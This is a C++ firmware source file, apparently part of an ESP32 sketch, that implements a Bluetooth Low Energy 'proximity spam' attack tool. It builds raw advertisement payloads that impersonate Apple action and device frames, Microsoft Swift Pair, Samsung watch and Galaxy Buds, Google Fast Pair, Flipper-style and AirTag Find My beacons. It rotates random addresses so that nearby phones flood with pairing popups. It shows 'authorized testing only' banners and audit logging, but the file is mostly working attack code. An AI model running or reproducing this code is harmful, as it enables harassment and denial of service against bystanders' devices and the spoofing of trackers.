// AWOKxDAG — BLE proximity spam tester (compiled as part of the sketch)
//
// Rotates legacy BLE advertising payloads modeled on common vendor proximity
// pairing formats. Every cycle uses a fresh non-connectable legacy
// advertisement (<= 31 bytes) and a fresh random static address. Active RF
// testing only: BLE spam is intentionally unavailable on the headless bridge
// because that chip's BLE radio hosts the phone's GATT link.

#if (CONFIG_BT_NIMBLE_ROLE_BROADCASTER && !CONFIG_BT_NIMBLE_EXT_ADV && \
     !defined(AWOK_HEADLESS))
#define AWOK_BLE_ATTACK_SUPPORTED 1
#else
#define AWOK_BLE_ATTACK_SUPPORTED 0
#endif

const char* const kBleAttackNames[] = {
    "Sour Apple", "Apple Juice", "SwiftPair", "Samsung",
    "Fast Pair",  "Flipper",     "Spam All",  "FindMy Spoof",
    "Samsung Buds"};
const char* const kBleAttackDetails[] = {
    "Apple action proximity spam", "Apple device proximity spam",
    "Microsoft Swift Pair advertiser", "Samsung Galaxy watch advertiser",
    "Google Fast Pair advertiser", "Flipper Zero-style advertiser",
    "Rotate every BLE spam profile", "AirTag offline-finding advertiser",
    "Samsung EasySetup Buds advertiser"};
constexpr int kBleAttackModeCount =
    static_cast<int>(sizeof(kBleAttackNames) / sizeof(kBleAttackNames[0]));

int bleAttackModeCount() { return kBleAttackModeCount; }
const char* bleAttackName(int mode) {
  if (mode < 0 || mode >= kBleAttackModeCount) return "BLE Spam";
  return kBleAttackNames[mode];
}
const char* bleAttackDetail(int mode) {
  if (mode < 0 || mode >= kBleAttackModeCount) return "";
  return kBleAttackDetails[mode];
}

int bleAttackMode = 0;
int bleAttackCurrentProfile = 0;
uint32_t bleAttackStartMs = 0;
uint32_t bleAttackLastCycleMs = 0;
uint32_t bleAttackLastDrawMs = 0;
uint32_t bleAttackFramesSent = 0;
uint32_t bleAttackStartFailures = 0;
int bleAttackAllIndex = 0;

#if AWOK_BLE_ATTACK_SUPPORTED
const uint8_t kBleAppleActions[] = {
    0x27, 0x09, 0x02, 0x1E, 0x2B, 0x2F, 0x01, 0x06, 0x20,
    0x05, 0x0D, 0x14, 0x2D, 0xC0};  // HaleHound Sour Apple action types
const uint8_t kSamsungWatchModels[] = {
    0x1A, 0x02, 0x03, 0x06, 0x07, 0x08, 0x09, 0x0B, 0x0C,
    0x11, 0x12, 0x14, 0x16, 0x17, 0x1C, 0x1D, 0x20};
const uint8_t kSamsungBudsIds[][3] = {
    {0xEE, 0x7A, 0x01}, {0x9B, 0x7A, 0x01}, {0x9B, 0x7A, 0x02},
    {0x4E, 0x85, 0x01}, {0x4E, 0x85, 0x02}, {0x4E, 0x85, 0x03},
    {0xA7, 0x2F, 0x01}, {0xA7, 0x2F, 0x02}, {0xA7, 0x2F, 0x03},
    {0x74, 0x87, 0x01}, {0x74, 0x87, 0x02}, {0x74, 0x87, 0x03},
    {0xAE, 0x59, 0x01}, {0xAE, 0x59, 0x02}, {0xAE, 0x59, 0x03},
    {0x53, 0xD4, 0x01}, {0x53, 0xD4, 0x02}, {0xB6, 0xC4, 0x01},
    {0xB6, 0xC4, 0x02}, {0x11, 0xA0, 0x01}};
constexpr int kSamsungBudsIdCount =
    static_cast<int>(sizeof(kSamsungBudsIds) / sizeof(kSamsungBudsIds[0]));
const uint8_t kSamsungBudsHdr[] = {0x42, 0x09, 0x81, 0x02, 0x14,
                                   0x15, 0x03, 0x21, 0x01, 0x09};
const uint8_t kSamsungBudsTail[] = {0x06, 0x3C, 0x94, 0x8E, 0x00,
                                    0x00, 0x00, 0x00, 0xC7, 0x00};
const int kBleAllProfiles[] = {0, 1, 2, 3, 4, 5, 7, 8};
constexpr int kBleAllProfileCount =
    static_cast<int>(sizeof(kBleAllProfiles) / sizeof(kBleAllProfiles[0]));

uint8_t bleAttackRandByte() { return static_cast<uint8_t>(esp_random() & 0xFF); }

char bleAttackRandChar() {
  static const char kAlphabet[] = "ABCDEFGHJKLMNPQRSTUVWXYZ";
  return kAlphabet[esp_random() % (sizeof(kAlphabet) - 1)];
}

size_t buildBleAttackAdv(int profile, uint8_t* out) {
  switch (profile) {
    case 0: {  // Sour Apple: Apple proximity action frame
      out[0] = 0x0A;
      out[1] = 0xFF;
      out[2] = 0x4C;
      out[3] = 0x00;
      out[4] = 0x0F;
      out[5] = 0x05;
      out[6] = 0xC0;
      out[7] = kBleAppleActions[esp_random() %
                                (sizeof(kBleAppleActions) /
                                 sizeof(kBleAppleActions[0]))];
      out[8] = bleAttackRandByte();
      out[9] = bleAttackRandByte();
      out[10] = bleAttackRandByte();
      return 11;
    }
    case 1: {  // Apple Juice: Apple device proximity frame
      static const uint8_t kModels[][2] = {
          {0x02, 0x20}, {0x0F, 0x20}, {0x13, 0x20}, {0x14, 0x20},
          {0x0E, 0x20}, {0x0A, 0x20}, {0x00, 0x55}, {0x0C, 0x20},
          {0x11, 0x20}, {0x05, 0x20}, {0x10, 0x20}, {0x09, 0x20},
          {0x17, 0x20}, {0x12, 0x20}, {0x16, 0x20},
          {0x19, 0x20}, {0x24, 0x20}, {0x03, 0x20},
          {0x0B, 0x20}, {0x06, 0x20}, {0x1C, 0x20}};
      const uint8_t* model = kModels[esp_random() % (sizeof(kModels) / 2)];
      out[0] = 0x14;
      out[1] = 0xFF;
      out[2] = 0x4C;
      out[3] = 0x00;
      out[4] = 0x07;
      out[5] = 0x0F;
      out[6] = 0x00;
      out[7] = model[0];
      out[8] = model[1];
      out[9] = 0xAC;
      out[10] = 0x90;
      out[11] = 0x85;
      out[12] = 0x75;
      out[13] = 0x94;
      out[14] = 0x65;
      for (int i = 15; i < 20; ++i) out[i] = bleAttackRandByte();
      out[20] = 0x00;
      return 21;
    }
    case 2: {  // Microsoft Swift Pair
      const int nameLen = 4 + static_cast<int>(esp_random() % 5);
      const int total = 6 + nameLen;
      out[0] = static_cast<uint8_t>(total);
      out[1] = 0xFF;
      out[2] = 0x06;
      out[3] = 0x00;
      out[4] = 0x03;
      out[5] = 0x00;
      out[6] = 0x80;
      for (int i = 0; i < nameLen; ++i) out[7 + i] = bleAttackRandChar();
      return total + 1;
    }
    case 3: {  // Samsung watch proximity beacon
      out[0] = 0x0E;
      out[1] = 0xFF;
      out[2] = 0x75;
      out[3] = 0x00;
      const uint8_t fixed[] = {0x01, 0x00, 0x02, 0x00, 0x01,
                               0x01, 0xFF, 0x00, 0x00, 0x43};
      memcpy(out + 4, fixed, sizeof(fixed));
      out[14] = kSamsungWatchModels[esp_random() %
                                     (sizeof(kSamsungWatchModels) /
                                      sizeof(kSamsungWatchModels[0]))];
      return 15;
    }
    case 4: {  // Google Fast Pair
      out[0] = 0x03;
      out[1] = 0x03;
      out[2] = 0x2C;
      out[3] = 0xFE;
      out[4] = 0x06;
      out[5] = 0x16;
      out[6] = 0x2C;
      out[7] = 0xFE;
      out[8] = 0x00;
      out[9] = 0xB7;
      out[10] = 0x27;
      out[11] = 0x02;
      out[12] = 0x0A;
      out[13] = static_cast<uint8_t>((esp_random() % 120) - 100);
      return 14;
    }
    case 5: {  // Flipper Zero-style advertisement
      out[0] = 0x02;
      out[1] = 0x01;
      out[2] = 0x06;
      out[3] = 0x06;
      out[4] = 0x09;
      for (int i = 0; i < 5; ++i) out[5 + i] = bleAttackRandChar();
      out[10] = 0x03;
      out[11] = 0x02;
      out[12] = static_cast<uint8_t>(0x81 + (esp_random() % 3));
      out[13] = 0x30;
      out[14] = 0x02;
      out[15] = 0x0A;
      out[16] = 0x00;
      out[17] = 0x09;  // manufacturer data length (type + company + 6 bytes)
      out[18] = 0xFF;
      out[19] = 0xBA;
      out[20] = 0x0F;
      out[21] = 0x4C;
      out[22] = 0x75;
      out[23] = 0x67;
      out[24] = 0x26;
      out[25] = 0xE1;
      out[26] = 0x80;
      return 27;
    }
    case 7: {  // Apple Find My / AirTag offline-finding spoof
      out[0] = 0x1E;
      out[1] = 0xFF;
      out[2] = 0x4C;
      out[3] = 0x00;
      out[4] = 0x12;
      out[5] = 0x19;
      out[6] = 0x00;
      for (int i = 7; i < 31; ++i) out[i] = bleAttackRandByte();
      return 31;
    }
    case 8: {  // Samsung Galaxy Buds EasySetup (HaleHound payload)
      out[0] = 0x02;
      out[1] = 0x01;
      out[2] = 0x06;
      out[3] = 0x1B;  // AD length: 27 bytes follow
      out[4] = 0xFF;
      out[5] = 0x75;  // Samsung company ID (low)
      out[6] = 0x00;
      memcpy(out + 7, kSamsungBudsHdr, sizeof(kSamsungBudsHdr));
      const uint8_t* id =
          kSamsungBudsIds[esp_random() % static_cast<uint32_t>(kSamsungBudsIdCount)];
      out[17] = id[0];
      out[18] = id[1];
      out[19] = 0x01;  // separator
      out[20] = id[2];
      memcpy(out + 21, kSamsungBudsTail, sizeof(kSamsungBudsTail));
      return 31;
    }
    default:
      return 0;
  }
}

void emitBleAttackAdvertisement() {
  int profile = bleAttackMode;
  if (profile == 6) {
    profile = kBleAllProfiles[bleAttackAllIndex % kBleAllProfileCount];
    ++bleAttackAllIndex;
  }
  bleAttackCurrentProfile = profile;

  uint8_t raw[31] = {0};
  const size_t len = buildBleAttackAdv(profile, raw);
  if (len == 0) return;

  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  if (!adv) return;
  if (adv->isAdvertising()) adv->stop();

  uint8_t addr[6];
  for (int i = 0; i < 6; ++i) addr[i] = bleAttackRandByte();
  addr[0] = static_cast<uint8_t>((addr[0] & 0xFE) | 0x02);  // unicast, local
  addr[5] = static_cast<uint8_t>((addr[5] & 0x3F) | 0xC0);  // random static
  NimBLEDevice::setOwnAddr(addr);
  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);

  adv->clearData();
  adv->setConnectableMode(BLE_GAP_CONN_MODE_NON);
  adv->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);
  adv->setMinInterval(0x20);
  adv->setMaxInterval(0x20);
  NimBLEAdvertisementData data;
  if (!data.addData(raw, len)) {
    ++bleAttackStartFailures;
    return;
  }
  if (!adv->setAdvertisementData(data)) {
    ++bleAttackStartFailures;
    return;
  }
  if (adv->start(0)) {
    ++bleAttackFramesSent;
  } else {
    ++bleAttackStartFailures;
  }
}
#endif  // AWOK_BLE_ATTACK_SUPPORTED

void drawBleAttack() {
  currentView = View::kBleAttack;
  display.fillScreen(kBackground);
#if !AWOK_BLE_ATTACK_SUPPORTED
  drawHeader("BLE SPAM", "not available on this build");
  display.setTextSize(1);
  display.setTextColor(kWarn, kBackground);
  display.setCursor(scaleX(8), scaleY(64));
  display.print("BLE spam is disabled here.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(8), scaleY(84));
#ifdef AWOK_HEADLESS
  display.print("Bridge BLE hosts the phone link.");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("Use the screen unit for BLE spam.");
#else
  display.print("NimBLE broadcaster role is off.");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("Rebuild with broadcaster enabled.");
#endif
  drawConfirmBanner();
  drawFooter("Back", "Home");
  return;
#else
  const int mode = (bleAttackMode >= 0 && bleAttackMode < kBleAttackModeCount)
                       ? bleAttackMode
                       : 0;
  const int profile =
      (bleAttackCurrentProfile >= 0 && bleAttackCurrentProfile < kBleAttackModeCount)
          ? bleAttackCurrentProfile
          : mode;
  drawHeader("BLE SPAM", String(kBleAttackNames[mode]) + " | authorized use");
  display.setTextSize(2);
  display.setTextColor(bleAttackActive ? kBad : kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(52));
  display.print(bleAttackActive ? "SPAMMING" : "IDLE");

  display.setTextSize(1);
  display.setTextColor(kForeground, kBackground);
  display.setCursor(scaleX(6), scaleY(90));
  display.printf("Cycles sent: %lu",
                 static_cast<unsigned long>(bleAttackFramesSent));
  display.setCursor(scaleX(6), scaleY(104));
  display.printf("Profile: %s", kBleAttackNames[profile]);
  display.setCursor(scaleX(6), scaleY(118));
  display.printf("Failures: %lu",
                 static_cast<unsigned long>(bleAttackStartFailures));
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(132));
  display.printf("Interval: %lu ms | 31 B max",
                 static_cast<unsigned long>(kBleAttackCycleMs));

  display.drawFastHLine(scaleX(6), scaleY(148), scaleX(228), kPanel);
  display.setTextColor(kBad, kBackground);
  display.setCursor(scaleX(6), scaleY(158));
  display.print("Authorized testing only.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(176));
  display.print("Broadcasts rotating vendor proximity");
  display.setCursor(scaleX(6), scaleY(188));
  display.print("advertisements with fresh addresses.");
  display.setCursor(scaleX(6), scaleY(200));
  display.print("Nearby phones may show pairing popups.");
  display.setCursor(scaleX(6), scaleY(212));
  display.print("Use only where transmission is allowed.");
  drawConfirmBanner();
  drawFooter("Back", bleAttackActive ? "Stop" : "Start");
#endif
}

void startBleAttackMode(int mode) {
  if (mode < 0 || mode >= kBleAttackModeCount) return;
  bleAttackMode = mode;
#if !AWOK_BLE_ATTACK_SUPPORTED
  bleAttackActive = false;
  Serial.println("[blespam] unsupported on this build");
  drawBleAttack();
  return;
#else
  if (!confirmActiveTest(kBleAttackNames[mode])) {
    bleAttackActive = false;
    drawBleAttack();
    return;
  }
  if (!stopActiveTools()) return;
  if (!ensureBleReady(false)) {
    bleAttackActive = false;
    drawBleAttack();
    return;
  }
  bleAttackCurrentProfile = mode;
  bleAttackStartMs = millis();
  bleAttackLastCycleMs = 0;
  bleAttackLastDrawMs = millis();
  bleAttackFramesSent = 0;
  bleAttackStartFailures = 0;
  bleAttackAllIndex = 0;
  signalMonitorActive = false;
  bleAttackActive = true;
  recordFirmwareAudit("active_test", "ble_spam_start", "success",
                      String("mode=") + kBleAttackNames[mode]);
  Serial.printf("[blespam] started mode=%s\n", kBleAttackNames[mode]);
  drawBleAttack();
  emitBleAttackAdvertisement();
  bleAttackLastCycleMs = millis();
#endif
}

void stopBleAttack() {
  if (!bleAttackActive) return;
  bleAttackActive = false;
#if AWOK_BLE_ATTACK_SUPPORTED
  if (NimBLEDevice::isInitialized()) {
    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    if (adv) {
      adv->stop();
      adv->clearData();
    }
  }
#endif
  recordFirmwareAudit("active_test", "ble_spam_stop", "success",
                      String("mode=") +
                          kBleAttackNames[(bleAttackMode >= 0 &&
                                           bleAttackMode < kBleAttackModeCount)
                                              ? bleAttackMode
                                              : 0] +
                          "; frames=" + String(bleAttackFramesSent));
  Serial.printf("[blespam] stopped; %lu profile(s)\n",
                static_cast<unsigned long>(bleAttackFramesSent));
#if AWOK_BLE_ATTACK_SUPPORTED
  releaseBleMemory();
#endif
}

void updateBleAttack() {
  if (!bleAttackActive || currentView != View::kBleAttack) return;
#if AWOK_BLE_ATTACK_SUPPORTED
  const uint32_t now = millis();
  if (now - bleAttackLastCycleMs >= kBleAttackCycleMs) {
    bleAttackLastCycleMs = now;
    emitBleAttackAdvertisement();
  }
  if (now - bleAttackLastDrawMs >= kBleAttackRedrawMs) {
    bleAttackLastDrawMs = now;
    drawBleAttack();
  }
#endif
}
